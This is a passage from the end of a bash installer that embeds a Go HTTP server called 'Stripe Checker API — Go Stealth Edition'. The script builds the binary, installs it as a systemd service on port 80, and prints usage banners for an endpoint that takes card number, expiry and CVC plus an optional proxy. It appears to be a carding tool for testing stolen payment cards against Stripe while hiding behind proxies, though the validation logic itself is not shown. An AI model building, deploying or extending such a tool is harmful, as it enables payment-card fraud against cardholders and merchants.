			cc, _ = url.QueryUnescape(rest)
		}
	}
	px := q.Get("proxy")

	if cc == "" {
		json.NewEncoder(w).Encode(map[string]string{
			"error": "usage: /stripe?cc=NUM|MM|YY|CVC&proxy=H:P:U:P",
		})
		return
	}
	json.NewEncoder(w).Encode(run(cc, px))
}

func sFrom(m map[string]interface{}, ks ...string) string {
	for _, k := range ks {
		if v, ok := m[k].(string); ok && v != "" {
			return v
		}
	}
	return ""
}
func trunc(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n]
}
func max0(a int) int {
	if a < 0 {
		return 0
	}
	return a
}

func main() {
	rand.Seed(time.Now().UnixNano())

	mux := http.NewServeMux()
	mux.HandleFunc("/stripe", handler)
	mux.HandleFunc("/health", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]string{"status": "alive"})
	})

	log.Println("╔══════════════════════════════════════════════════════╗")
	log.Println("║  STRIPE CHECKER API — GO STEALTH EDITION              ║")
	log.Println("║  Port: 80                                             ║")
	log.Println("║  GET /stripe?cc=CARD|MM|YY|CVC                        ║")
	log.Println("║  GET /stripe?cc=CARD|MM|YY|CVC&proxy=H:P:U:P          ║")
	log.Println("║  GET /health                                           ║")
	log.Println("╚══════════════════════════════════════════════════════╝")

	srv := &http.Server{
		Addr: ":80", Handler: mux,
		ReadTimeout: 10 * time.Second, WriteTimeout: 120 * time.Second, IdleTimeout: 60 * time.Second,
	}
	log.Fatal(srv.ListenAndServe())
}
MAINGO

    log "project files created"
}

# ── build ──
build_binary() {
    log "building binary..."
    cd "$INSTALL_DIR"
    export PATH=$PATH:/usr/local/go/bin
    export GOPATH=/root/go

    go mod download
    CGO_ENABLED=0 go build -ldflags="-s -w" -o "$BINARY_NAME" .

    log "binary built: ${INSTALL_DIR}/${BINARY_NAME}"
}

# ── systemd service ──
install_service() {
    log "installing systemd service..."

    cat > /etc/systemd/system/${SERVICE_NAME}.service << EOF
[Unit]
Description=Stripe Checker API — Go Stealth Edition
After=network.target
Wants=network-online.target

[Service]
Type=simple
ExecStart=${INSTALL_DIR}/${BINARY_NAME}
WorkingDirectory=${INSTALL_DIR}
Restart=always
RestartSec=3
LimitNOFILE=65535
StandardOutput=journal
StandardError=journal
SyslogIdentifier=${SERVICE_NAME}

# security hardening
NoNewPrivileges=true
ProtectSystem=strict
ReadWritePaths=${INSTALL_DIR}
PrivateTmp=true

[Install]
WantedBy=multi-user.target
EOF

    systemctl daemon-reload
    systemctl enable "${SERVICE_NAME}" >/dev/null 2>&1
    systemctl restart "${SERVICE_NAME}"

    sleep 2

    if systemctl is-active --quiet "${SERVICE_NAME}"; then
        log "service ${SERVICE_NAME} is ${GREEN}running${NC}"
    else
        warn "service might have failed — check: journalctl -u ${SERVICE_NAME} -f"
    fi
}

# ── summary ──
print_summary() {
    LOCAL_IP=$(hostname -I 2>/dev/null | awk '{print $1}' || echo "YOUR_IP")

    echo ""
    echo -e "${CYAN}╔══════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║  STRIPE CHECKER API — DEPLOYED                       ║${NC}"
    echo -e "${CYAN}╠══════════════════════════════════════════════════════╣${NC}"
    echo -e "${CYAN}║${NC}  Install dir:  ${INSTALL_DIR}"
    echo -e "${CYAN}║${NC}  Service:      ${SERVICE_NAME}"
    echo -e "${CYAN}║${NC}  Port:         80"
    echo -e "${CYAN}║${NC}"
    echo -e "${CYAN}║${NC}  ${GREEN}Endpoints:${NC}"
    echo -e "${CYAN}║${NC}  GET /stripe?cc=NUM|MM|YY|CVC"
    echo -e "${CYAN}║${NC}  GET /stripe?cc=NUM|MM|YY|CVC&proxy=user:pass@host:port"
    echo -e "${CYAN}║${NC}  GET /health"
    echo -e "${CYAN}║${NC}"
    echo -e "${CYAN}║${NC}  ${GREEN}Test:${NC}"
    echo -e "${CYAN}║${NC}  curl http://${LOCAL_IP}/health"
    echo -e "${CYAN}║${NC}  curl http://${LOCAL_IP}/stripe?cc=4111111111111111|12|28|123"
    echo -e "${CYAN}║${NC}"
    echo -e "${CYAN}║${NC}  ${GREEN}Management:${NC}"
    echo -e "${CYAN}║${NC}  sudo systemctl status ${SERVICE_NAME}"
    echo -e "${CYAN}║${NC}  sudo systemctl restart ${SERVICE_NAME}"
    echo -e "${CYAN}║${NC}  sudo journalctl -u ${SERVICE_NAME} -f"
    echo -e "${CYAN}╚══════════════════════════════════════════════════════╝${NC}"
    echo ""
}

# ── main ──
main() {
    echo ""
    echo -e "${CYAN}╔══════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║  STRIPE CHECKER API — INSTALLER                      ║${NC}"
    echo -e "${CYAN}║  Ubuntu / Debian / Arch Linux                        ║${NC}"
    echo -e "${CYAN}╚══════════════════════════════════════════════════════╝${NC}"
    echo ""

    install_deps
    install_go
    setup_project
    build_binary
    install_service
    print_summary
}

main "$@"
